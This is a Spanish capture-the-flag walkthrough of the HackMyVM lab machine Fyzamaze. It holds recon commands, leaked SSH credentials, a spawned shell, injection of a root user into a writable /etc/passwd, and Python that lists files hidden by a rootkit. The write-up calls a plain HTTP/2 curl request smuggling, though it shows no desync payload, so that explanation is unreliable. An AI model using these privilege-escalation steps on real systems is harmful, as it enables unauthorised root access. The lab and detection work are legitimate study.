---
title: "Fyzamaze — HackMyVM"
machine: Fyzamaze
platform: HackMyVM
os: Linux
difficulty: Medium
vector: "HTTP/2 Request Smuggling (H2.CL) → /admin bypass → SSH (peeker) → SSH tunnel to ttyd → www-data → /etc/passwd manipulation → root → rootkit Caraxes (getdents bypass)"
tags: [http2-smuggling, h2cl, werkzeug, ssh, ttyd, ssh-tunneling, passwd-writable, rootkit, kernel-module, getdents, caraxes, systemd]
---

Máquina de HackMyVM basada en Debian con una aplicación Werkzeug que soporta HTTP/2, vulnerable a HTTP/2 Request Smuggling (H2.CL) para bypasear el proxy `/admin`. La escalada combina un túnel SSH hacia `ttyd` (terminal web), escritura en `/etc/passwd` y detección de un rootkit de kernel (Caraxes) que oculta la flag final mediante hook de `getdents64`.
<!--more-->


## 1. Reconocimiento

Iniciamos con el reconocimiento del objetivo de ataque.

```bash
arp-scan -I enp0s3 10.20.2.0/24
```

```text
...
10.20.2.1       52:54:00:12:35:00       QEMU
10.20.2.2       52:54:00:12:35:00       QEMU
10.20.2.3       08:00:27:8e:56:1e       PCS Systemtechnik GmbH
10.20.2.26      08:00:27:a0:9c:7e       PCS Systemtechnik GmbH
...
```

Hacemos ping

```bash
ping -c 4 10.20.2.26
```

```text
PING 10.20.2.26 (10.20.2.26) 56(84) bytes de datos.
64 bytes desde 10.20.2.26: icmp_seq=1 ttl=64 tiempo=0.598 ms
64 bytes desde 10.20.2.26: icmp_seq=2 ttl=64 tiempo=0.476 ms
64 bytes desde 10.20.2.26: icmp_seq=3 ttl=64 tiempo=0.593 ms
64 bytes desde 10.20.2.26: icmp_seq=4 ttl=64 tiempo=0.372 ms
```

Aparentemente estamos frrente aun SO Linux, ejecutemos `nmap` para descubrir puertos abiertos.

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.20.2.26 -oG allPorts
```

```text
...
PORT    STATE SERVICE REASON
22/tcp  open  ssh     syn-ack ttl 64
80/tcp  open  http    syn-ack ttl 64
443/tcp open  https   syn-ack ttl 64
MAC Address: 08:00:27:A0:9C:7E (Oracle VirtualBox virtual NIC)
...
```

## 2. Enumeración

Ahora veamos más detalladamente que servicios se ejecutan en los puertos encontrados

```bash
nmap -sCV -p 22,80,443 10.20.2.26 -oN target.txt
```

 ```text
 PORT    STATE SERVICE  VERSION
 22/tcp  open  ssh      OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
 80/tcp  open  http     Werkzeug httpd 3.1.9 (Python 3.13.5)
 |_http-title: AmazeCTF - Home
 |_http-server-header: Werkzeug/3.1.9 Python/3.13.5
 443/tcp open  ssl/http Werkzeug httpd 3.1.9 (Python 3.13.5)
 |_http-title: AmazeCTF - Home
 | tls-alpn: 
 |   http/1.1
 |_  h2
 |_http-server-header: Werkzeug/3.1.9 Python/3.13.5
 | ssl-cert: Subject: commonName=192.168.124.132/organizationName=AmazeCTF/stateOrProvinceName=State/countryName=US
 | Not valid before: 2026-10-24T09:39:28
 |_Not valid after:  2027-10-24T09:39:28
 |_ssl-date: TLS randomness does not represent time
 MAC Address: 08:00:27:A0:9C:7E (Oracle VirtualBox virtual NIC)
 Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
 ```

Como vemos en la salida anterior en este objetivo tenemos corriendo `OpenSSH 10.0` en el puerto `22` y `Werkzeug 3.1.19` en los puertos `80 y 443`, 
en este punto hayq eu tomar algo en cuenta, la respuesta del sertvico en el puerto `443`, ya que, además de soportar `HTTP/1.1` también soporta 
ofocialmente `HTTP/2`. Esto es importante porque podemos intentar un `bypass` para la vulnerabilidad `HTTP/2 Request Smuggling (H2.CL)`.

```bash
curl -sk --http2-prior-knowledge "https://10.20.2.26/admin" 
``` 

| Comando | Descripción |
| :--- | :--- | 
| `curl` | Herramienta de línea de comandos para transferir datos con URLs.|
| `-s (silent)` | Modo silencioso. Oculta la barra de progreso y los mensajes de error estándar de curl |
| `-k (insecure)` | Le dice a curl que **ignore las advertencias de certificados SSL/TLS no válidos.** Sin esta bandera, curl rechazaría la conexión por seguridad.|
| `--http2-prior-knowledge` | Le ordena a curl que use el protocolo HTTP/2 directamente, sin intentar primero una negociación HTTP/1.1 |
| `"https://10.20.2.26/admin"` | El objetivo. se está pidiendo el recurso `/admin` a través de una conexión cifrada. |

Con esto obtenemos

```text
...
<div class="section">
            <div class="section-title">2. Exploitation Execution Summary</div>
            <div class="code-block">
                Vulnerability Class: HTTP/2 Request Smuggling (H2.CL)<br>
                Access Method: Bypassed /admin Proxy Restriction via Desync Payload<br>
                Execution State: Smuggled internal request successfully processed by backend.
            </div>
        </div>

        <div class="section">
            <div class="section-title">3. Retrieved Privileged Credentials</div>
            <div class="credentials">
                Username: <span>peeker</span><br>
                Password: <span>PeakPeeking#cherrypickin'</span>
            </div>
        </div>
...
```

Como podemos observar se ha logrado hacerun `bypass` exitoso al recurso `/admin` que originalmente aparecia con codigo `403` como inaccesible.
De esta pagina nos interesa la segunda seccion de donde obtenemos:

- `username`: peeker
- `password`: PeakPeeking#cherrypickin'

## 3. Acceso

Esta informacion es relevante porque si recordamos en la enumeracion realizzada con `nmap` tenemos abierto el puerto `22`, asi que podemos probar con:
`peeker:PeakPeeking#cherrypickin'`para conectarnos vía `SSH`

```bash
ssh peeker@10.20.2.26 #passwd: PeakPeeking#cherrypickin'
```

```text
Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Tue Dec  8 13:34:16 2026 from 192.168.1.16
peeker@amaze:~$
```

Si listamos el contenido de la carpeta actual, encontraremos ago interesante: `user.txt`.

## 4. Escalada de privilegios

Ahora que estamos como un usuario de sistema, podemos hacer varias comprobaciones para ver si existen binarios con `SUID` o `SGID` tambien revisar tareas programadas con `cron` o ver que procesos estan ejecutandose y quien los ejecuta. Vamos a comprobar este último.

```bash
ps aux
```

```text
...
root         757  0.0  0.1   7076  3336 ?        Ss   09:11   0:00 /bin/bash /var/opt/caraxes_watchdog.sh
www-data     760  0.0  0.0   1568  1100 ?        Ss   09:11   0:00 /usr/local/bin/ttyd -W -i 127.0.0.1 -p 7681 -t theme {background:#1e1e1e} /var/opt/hardening
root         762  0.0  1.4  47816 29144 ?        Ss   09:11   0:03 /usr/src/backend/venv/bin/python3 /usr/src/backend/app.py
...
``` 
   
En este fragmento de la salida del comando `ps` encontramos algo intereante con el usuario `www-data`, vamos a desglozar el proceso para comprander
mejor.

| Elemento | Descripción |
| :--- | :--- |
| `www-data` | El proceso está siendo ejecutado por el usuario del servidor web. |
| `/usr/local/bin/ttyd` | Esta es una herramienta muy conocida que permite compartir una terminal a través de la web (básicamente, te da una shell en el navegador). |
| `-i 127.0.0.1 -p 7681` | El servidor `ttyd` está escuchando solo en la interfaz local (localhost) en el puerto 7681. No es accesible directamente desde tu máquina de ataque a través de la red externa.|
| `/var/opt/hardening` | Esto significa que cada vez que alguien se conecta a esa terminal web, `ttyd` ejecuta el script o binario ubicado en `/var/opt/hardening`. |

Ahora veremos que permisos tiene el archivo `hardening`.

```bash
ls -la /var/opt/hardening
``` 

```text
-r-xr-x--- 1 www-data www-data 242632 Oct 24 10:59 /var/opt/hardening
```

Como podemos ver el propietario es `www-data` y solo este usuario o usuarios del grupo `www-data` pueden ejecutar y ver el contenido, por lo que
tendremos que establecer un tunel para acceder a la terminal desde el navegador web como uauario `www-data`.

```bash
ssh -N -L 8888:127.0.0.1:7681 peeker@10.20.2.26 
``` 

Despues en el navegador vamos a la dirección `http://localhost:8888`o `http://127.0.0.1:88` y si todo esta bien deberiamos tener una terminal ejecutandose desde el propio navegador.

![terminal]({{'/assets/img/amaze/01-terminal.png'|relative_url}})

Sin embargo, vemos que esta no es una terminal tipica de `bash`, sino un interprete de `python` podemos comprobar el usuario.

```python3
>>> import os
>>> os.system("id")
uid=33(www-data) gid=33(www-data) groups=33(www-data)
0
```

Obtenemos una shell interaxctiva

```python2
os.system("/bin/bash -i")
```

Uno de los archivos que se suelen revisar al momento de estar buscando una escalada de privilegios es el archivo `passwd` primero para verificar que usuarios pueden ejecutar una terminal y aprovechar para ver que permisos tiene y si es vulnerable a malas configuraciones y si se puede modificar.

```bash
ls -la /etc/passwd
```

```text
-rw-r--r-- 1 www-data www-data 1285 Oct 24 11:41 /etc/passwd
```

Encontramos que el propietario de este archivo es `www-data` lo cual significa que con el usuario actual que tenemos podemos modificarlo, asi que crearemos un usuario con privilegios de root mediante el cual nos conectaremos postriormente via `ssh`. En nuestra maquina atacante creamos la contraseña cifrada, esta es una practica que ya hemos realizado en otras auditorias.

```bash
openssl passwd -1 'toor1'
```

```text
$1$RuBVJLXh$F/aJKOKR9FC0svPnCwd9G/
```

En la terminal del navegador `/etc/passwd` con nano y agregamos la siguiente linea al final

```text
pwned:$1$RuBVJLXh$F/aJKOKR9FC0svPnCwd9G/:0:0::/root:/bin/bash
```

En la terminal donde nos conectamos por `ssh` con el usuario `peeker` elevamos privilegios.

```bash
su -
root@amaze:~#
```

Lo primero que podemos hacer es listar eñl directorio para ver lo que hay dentro, encontramos el archivo `root.txt` sin embargo al leerlo podemos darnos cuenta de que no es la informacion que buscamos y tenemos que seguir buscando la flag de `root`.

```bash
root@amaze:~# ls -la
total 28
drwx------  4 root root 4096 Oct 24 09:49 .
drwxr-xr-x 18 root root 4096 Dec  8 13:21 ..
lrwxrwxrwx  1 root root    9 Oct 23 10:05 .bash_history -> /dev/null
-rw-r--r--  1 root root  607 Oct 24 02:55 .bashrc
drwx------  3 root root 4096 Oct 23 09:57 .local
-rw-r--r--  1 root root  132 Jul 17 13:05 .profile
-rw-rw-r--  1 root root   62 Oct 23 21:56 root.txt # <- archivo falso
drwx------  2 root root 4096 Oct 23 09:39 .ssh
```

Otro de los lugares donde normalmente se suele buscar contenido o que es de interes es la carpeta `/mnt` ya que es un punto clave porque se utiliza para montar sistemas de archivos externos, unidades de red o volúmenes compartidos. Asi que buscaremos aquí a ver que encontramos.

```bash
ls -la /mnt
```

```text
drwxr-xr-x  3 root root 4096 Oct 24 02:37 .
drwxr-xr-x 18 root root 4096 Oct 24 02:37 ..
```

Aparentemente no hay nada, pero la clave aqui esta en <mark>la columna de enlaces (nlink)=3</mark>. Explicación: cada subdirectorio suma 1 al nlink del padre (por su entrada ..). nlink=3 (., .. del padre, .. de un hijo) = hay exactamente 1 subdirectorio que no se puede ver. Ahora cuando un directorio esta oculto pero no lo podemos ver con metodos tradicionales, normalmente es algun programa o malware quien lo oculta, por ejemplo un `rootkit`, podemos comprobar que existe algo oculto en la carpeta para estar mas seguros con:

```bash
cat > /tmp/nlink_sweep.sh <<'EOF'
#!/bin/bash
for r in "${@:-/}"; do
    find "$r" -xdev -type d 2>/dev/null | while read -r d; do
        nl=$(stat -c %h "$d" 2>/dev/null) || continue
        vis=$(find "$d" -mindepth 1 -maxdepth 1 -type d 2>/dev/null | wc -l)
        [ "$nl" -gt $((vis+2)) ] && echo "SUBDIRS OCULTOS EN: $d (nlink=$nl, visibles=$vis, ocultos=$((nl-vis-2)))"
    done
done
EOF
```

```bash
bash /tmp/nlink_sweep.sh /mnt /root /home
```

```text
SUBDIRS OCULTOS EN: /mnt (nlink=3, visibles=0, ocultos=1)
```

Ahora al momento de acceder a la sesion el directorio ya se encontraba oculto, esto quiere decir que muy probablemente algun proceso se encarga de ocultarlo en cada reinicio de la maquina, por consiguiente debe existir un archivo `.ko` que se esta agregando la funcionalidad de ocultar el directorio en el kernel, entonces podemos tratar de encontrar ese archivo.

```bash
grep -riE 'insmod|modprobe|\.ko' \
  /etc/systemd/system/ /usr/lib/systemd/system/ /etc/init.d/ \

```

```text
...
/etc/systemd/system/caraxes.service:ExecStart=/sbin/insmod /mnt/caraxes/caraxes.ko
/usr/lib/systemd/system/sys-fs-fuse-connections.mount:After=modprobe@fuse.service
/usr/lib/systemd/system/sys-fs-fuse-connections.mount:Requires=modprobe@fuse.service
...
```

De este fragmento de salida podemos ver el direcotio oculto y el archovivo `.ko` en `/mnt/caraxes/caraxes.ko` y podemos observar tambien `ExecStart=/sbin/insmod`. En Linux, la línea `ExecStart=/sbin/insmod` dentro de un archivo de servicio de `systemd (.service)` indica que el sistema debe cargar un módulo en el `kernel (núcleo)` al iniciar dicho servicio. Como ya sabemos que hay un ervicio podemos buscar coincidencias en `/etc/systemd/system/`.

```bash
ls /etc/systemd/system | grep -i "caraxes"
```

```text
caraxes.service
caraxes-watchdog.service
```

Veamos que hay en ambos archivos.

```bash
cat /etc/systemd/system/caraxes.service
```

```text
[Unit]
Description=Load Caraxes rootkit module
After=local-fs.target
Before=multi-user.target

[Service]
Type=oneshot
ExecStart=/sbin/insmod /mnt/caraxes/caraxes.ko
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target
```

```bash
cat /etc/systemd/system/caraxes-watchdog.service
```

```text
[Unit]
Description=Canary (Caraxes) File Honeypot Watchdog
After=network.target

[Service]
Type=simple
User=root
ExecStart=/bin/bash /var/opt/caraxes_watchdog.sh
Restart=always

[Install]
WantedBy=multi-user.target
```

Con todo esto nos queda claro que `/mnt/caraxes` existe, vamos a crear un script en python que imprime una línea por cada `fichero/directorio` que `\ls` te está ocultando, con tipo, uid:gid, tamaño y ruta.

```python
#!/usr/bin/env python3
# Lista entradas de directorio saltandose getdents64 (hookeado por el rootkit Caraxes)
# usando la syscall antigua getdents (x86_64: 78), que el rootkit NO hookea.
# Oculta solo por: nombre contiene "caraxes", uid==1001, gid==21 (ver rootkit.h).
# Uso: python3 find_hidden.py [rutas...]   (por defecto escanea /)
import os, sys, ctypes, struct, stat

libc = ctypes.CDLL(None, use_errno=True)
SYS_getdents = 78


def raw_listdir(path):
    fd = os.open(path, os.O_RDONLY | os.O_DIRECTORY)
    names = []
    try:
        size = 65536
        buf = ctypes.create_string_buffer(size)
        while True:
            n = libc.syscall(
                ctypes.c_long(SYS_getdents),
                ctypes.c_int(fd),
                ctypes.byref(buf),
                ctypes.c_int(size),
            )
            n = ctypes.c_long(n).value
            if n <= 0:  # 0 = fin, <0 = error
                break
            data = buf.raw[:n]
            off = 0
            while off + 18 <= n:
                # struct linux_dirent: u64 d_ino, u64 d_off, u16 d_reclen, char d_name[]
                d_ino, d_off, d_reclen = struct.unpack_from("<QQH", data, off)
                if d_reclen < 18 or off + d_reclen > n:
                    break
                nm = data[off + 18 : off + d_reclen].split(b"\x00", 1)[0]
                nm = nm.decode("utf-8", "surrogateescape")
                if nm not in (".", ".."):
                    names.append(nm)
                off += d_reclen
    finally:
        os.close(fd)
    return names


SKIP = {"/proc", "/sys", "/dev", "/run"}


def walk(path, depth=0):
    if path in SKIP or depth > 12:
        return
    try:
        entries = raw_listdir(path)
    except Exception:
        return
    for name in entries:
        full = os.path.join(path, name)
        try:
            st = os.lstat(full)  # stat no esta hookeado
        except Exception:
            continue
        hidden = ("caraxes" in name) or (st.st_uid == 1001) or (st.st_gid == 21)
        if hidden:
            kind = (
                "d"
                if stat.S_ISDIR(st.st_mode)
                else ("l" if stat.S_ISLNK(st.st_mode) else "f")
            )
            print(f"{kind} {st.st_uid}:{st.st_gid} {st.st_size:>8}  {full}", flush=True)
        if stat.S_ISDIR(st.st_mode) and not stat.S_ISLNK(st.st_mode):
            walk(full, depth + 1)


if __name__ == "__main__":
    roots = sys.argv[1:] or ["/"]
    for r in roots:
        walk(r)
```

Guardamos el script como `find_hidden.py` y lo ejecutamos.

```bash
python3 find_hidden.py /root /mnt /home /opt /srv /var
```

```text
f 0:0       71  /mnt/root_caraxes.txt
d 0:0     4096  /mnt/caraxes
f 0:0      258  /mnt/caraxes/.caraxes.ko.cmd
f 0:0       23  /mnt/caraxes/caraxes.mod
f 0:0      534  /mnt/caraxes/caraxes.c
f 0:0   114347  /mnt/caraxes/.caraxes.o.cmd
f 0:0    69469  /mnt/caraxes/.caraxes.mod.o.cmd
f 0:0      138  /mnt/caraxes/.caraxes.mod.cmd
f 0:0    45347  /mnt/caraxes/caraxes_logo.svg
f 0:0     2098  /mnt/caraxes/caraxes.mod.c
f 0:0   608296  /mnt/caraxes/caraxes.o
f 0:0   149424  /mnt/caraxes/caraxes.mod.o
f 0:0   765992  /mnt/caraxes/caraxes.ko
f 0:0      864  /var/opt/caraxes_watchdog.sh
```

Ya tenemos la ruta del archivo que nos interesa leer: `/mnt/root_caraxes.txt`

```bash
cat /mnt/root_caraxes.txt
```

## 5. Lecciones Aprendidas

- **HTTP/2 Request Smuggling (H2.CL):** Cuando un servidor backend (Werkzeug/Python) soporta HTTP/2 nativo pero el frontend proxy no lo valida correctamente, se pueden enviar requests "smuggleados" que el proxy no interpreta pero el backend sí. El flag `--http2-prior-knowledge` de `curl` es clave para forzar la conexión HTTP/2 directa y bypasear restricciones de rutas como `/admin`.
- **ttyd + SSH Tunneling:** `ttyd` expone una terminal en el navegador, pero si está bindeada a `127.0.0.1` no es accesible externamente. Un túnel SSH local (`ssh -N -L <puerto_local>:127.0.0.1:<puerto_remoto>`) es la forma estándar de acceder a servicios localhost remotos. Combinado con un usuario que tiene permisos sobre el binario que ejecuta `ttyd`, se convierte en una shell remota encubierta.
- **/etc/passwd writable:** Si `/etc/passwd` tiene permisos de escritura para el usuario actual (en este caso `www-data`), se puede inyectar manualmente un usuario con UID 0 (root) usando `openssl passwd -1` para generar el hash. Es una técnica clásica y confiable cuando `sudo` o SUID no están disponibles.
- **Detección de rootkits por `nlink`:** Un directorio con `nlink=3` pero 0 subdirectorios visibles (`ls`) indica que hay un subdirectorio oculto. Los rootkits de kernel suelen hookar `getdents64` para filtrar nombres, pero olvidan hookar la syscall antigua `getdents` (número 78 en x86_64). Usar `ctypes` para invocar directamente `syscall(78, ...)` permite listar entradas que `ls` no muestra.
- **Módulos de kernel (.ko) y systemd:** Los rootkits persistentes se cargan vía `insmod` en servicios `systemd` (`ExecStart=/sbin/insmod /ruta/al/modulo.ko`). Revisar `/etc/systemd/system/` con `grep -riE 'insmod|modprobe|\.ko'` es un paso obligatorio en la búsqueda de rootkits.

## 🎯 Attack Path

<div class="attack-path-graph">
  <div class="ap-node">
    <div class="ap-icon">1</div>
    <div class="ap-label">
      <span class="technique">HTTP/2<br>Smuggling</span>
      <span class="target">H2.CL → /admin</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">2</div>
    <div class="ap-label">
      <span class="technique">Creds Leak</span>
      <span class="target">peeker</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">3</div>
    <div class="ap-label">
      <span class="technique">SSH Access</span>
      <span class="target">peeker@amaze</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">4</div>
    <div class="ap-label">
      <span class="technique">SSH Tunnel<br>→ ttyd</span>
      <span class="target">www-data</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">5</div>
    <div class="ap-label">
      <span class="technique">/etc/passwd<br>Injection</span>
      <span class="target">UID 0 (root)</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node ap-root">
    <div class="ap-icon">👑</div>
    <div class="ap-label">
      <span class="technique">Rootkit<br>Caraxes</span>
      <span class="target">getdents bypass</span>
    </div>
  </div>
</div>